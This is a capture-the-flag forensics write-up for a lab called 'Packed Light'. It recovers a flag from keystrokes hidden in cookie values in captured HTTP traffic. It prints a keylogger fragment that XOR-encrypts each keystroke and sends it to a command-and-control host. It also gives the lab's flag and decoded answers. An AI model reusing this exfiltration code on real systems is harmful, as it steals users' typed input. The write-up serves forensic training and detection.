# HACKER HOLIDAYS: Packed Light

**Platform:** TryHackMe — Hacker Holidays 2026 | **Published:** Aug 8, 2026

## Challenge

The lab provides a zip file containing a packet capture (pcap). Fragmented packets inside it need to be reassembled to recover the flag.

## Solution

Unzipping and opening the pcap in Wireshark, then filtering to HTTP traffic, surfaces a request to `/temp/updates.py`. Following the HTTP stream reveals a Python keylogger script:

```python
import requests, base64
from pynput import keyboard

C2_URL = "http://byte-lotus-hotel.thm:8080/"

def getkey():
    p1 = "H0t3lSt@ff0Nly"
    p2 = "K3epS3cr3t!"
    return p1 + p2

def xor(data: bytes, key: bytes) -> bytes:
    return bytes(b ^ key[i % len(key)] for i, b in enumerate(data))

def sendltr(character):
    raw_bytes = character.encode('utf-8')
    encrypted = xor(raw_bytes, getkey().encode('utf-8'))
    b64_string = base64.b64encode(encrypted).decode('utf-8')
    headers = {
        "User-Agent": "Mozilla/5.0 ... ByteLotusClient/1.1",
        "Cookie": f"hotel_sess_state={b64_string}"
    }
    requests.get(C2_URL, headers=headers, timeout=0.5)
```

Every keystroke is individually XOR-encrypted with the key `H0t3lSt@ff0NlyK3epS3cr3t!` and base64-encoded, then exfiltrated one character at a time inside a cookie value on a GET request.

Filtering for every matching request and pulling the `hotel_sess_state` cookie value from each gives a sequence of base64 strings (`HA==`, `AA==`, `BQ==`, `Mw==`, ...). Decoding each with CyberChef (base64-decode → XOR with the same key) recovers one character per request:

```
HA==T   AA==H   BQ==M   Mw=={   Hg==V   ew==3   Og==r   fA==4   Fw==_
eQ==1   Ow==s   Fw==_   Pw==w   fA==4   PA==t   Kw==c   IA==h   eQ==1
Jg==n   Lw==g   Fw==_   eA==0   Pg==v   LQ==e   Gg==R   Fw==_   MQ==Y
eA==0   PQ==U   NQ==}
```

Reassembling the decoded characters in packet order reconstructs the flag.

## Flag

```
THM{V3r4_1s_w4tch1ng_0ver_y0u}
```

## Key Takeaways

- Per-character keylogger exfiltration over HTTP cookies is slow but easy to miss in casual traffic review — always check for unusually frequent, near-identical requests.
- A hardcoded XOR key found in a leaked script is often reused across the entire exfil channel — once you have it, decoding the rest is mechanical.
